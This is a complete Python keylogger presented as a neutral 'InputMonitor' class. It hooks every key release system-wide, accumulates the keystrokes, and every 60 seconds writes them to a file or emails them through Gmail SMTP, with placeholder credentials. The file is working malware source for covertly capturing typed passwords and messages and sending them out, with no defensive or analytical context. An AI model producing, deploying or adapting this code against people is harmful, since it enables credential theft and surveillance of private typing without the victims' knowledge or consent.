import keyboard
import smtplib
import threading
from datetime import datetime
from email.mime.text import MIMEText
from email.mime.multipart import MIMEMultipart

class InputMonitor:
    def __init__(self, interval, report_method="email", email_addr="", email_pass=""):
        self.interval = interval
        self.report_method = report_method
        self.email_addr = email_addr
        self.email_pass = email_pass
        self.log = ""
        self.start_dt = datetime.now()
        self.end_dt = datetime.now()

    def callback(self, event):
        """
        Callback function invoked whenever a key release event happens.
        """
        name = event.name
        if len(name) > 1:
            # Handle special keys
            if name == "space":
                name = " "
            elif name == "enter":
                name = "[ENTER]\n"
            elif name == "decimal":
                name = "."
            else:
                name = name.replace(" ", "_")
                name = f"[{name.upper()}]"
        
        self.log += name

    def send_mail(self, message):
        """
        Sends the accumulated log via SMTP using proper MIME encoding.
        """
        if not self.email_addr or not self.email_pass:
            return

        msg = MIMEMultipart()
        msg['From'] = self.email_addr
        msg['To'] = self.email_addr
        msg['Subject'] = f"Log Report - {self.start_dt}"
        
        # UTF-8 encoding ensures non-Latin characters don't crash the script
        msg.attach(MIMEText(message, 'plain', 'utf-8'))

        try:
            server = smtplib.SMTP('smtp.gmail.com', 587)
            server.starttls()
            server.login(self.email_addr, self.email_pass)
            server.send_message(msg)
            server.quit()
        except Exception as e:
            print(f"Error sending email: {e}")

    def report(self):
        """
        This function gets called every `self.interval` seconds.
        """
        if self.log:
            self.end_dt = datetime.now()
            
            if self.report_method == "email":
                self.send_mail(self.log)
            elif self.report_method == "file":
                self.report_to_file()
            
            # Reset the log and timer
            self.start_dt = datetime.now()
            self.log = ""
        
        timer = threading.Timer(interval=self.interval, function=self.report)
        timer.daemon = True
        timer.start()

    def report_to_file(self):
        """
        Saves logs locally if email reporting is disabled.
        """
        filename = f"log-{str(self.start_dt)[:-7].replace(' ', '-').replace(':', '')}.txt"
        with open(filename, "w", encoding="utf-8") as f:
            f.write(self.log)
        print(f"[+] Saved {filename}")

    def start(self):
        self.start_dt = datetime.now()
        # Hook the callback
        keyboard.on_release(callback=self.callback)
        # Start the reporting loop
        self.report()
        # Block the main thread
        keyboard.wait()

if __name__ == "__main__":
    # Configuration
    # NOTE: For production, load these from environment variables!
    SEND_REPORT_EVERY = 60 # seconds
    EMAIL_ADDRESS = "your_email@gmail.com"
    EMAIL_PASSWORD = "your_app_password" 

    monitor = InputMonitor(
        interval=SEND_REPORT_EVERY, 
        report_method="file", # Change to "email" to enable SMTP
        email_addr=EMAIL_ADDRESS,
        email_pass=EMAIL_PASSWORD
    )
    
    monitor.start()
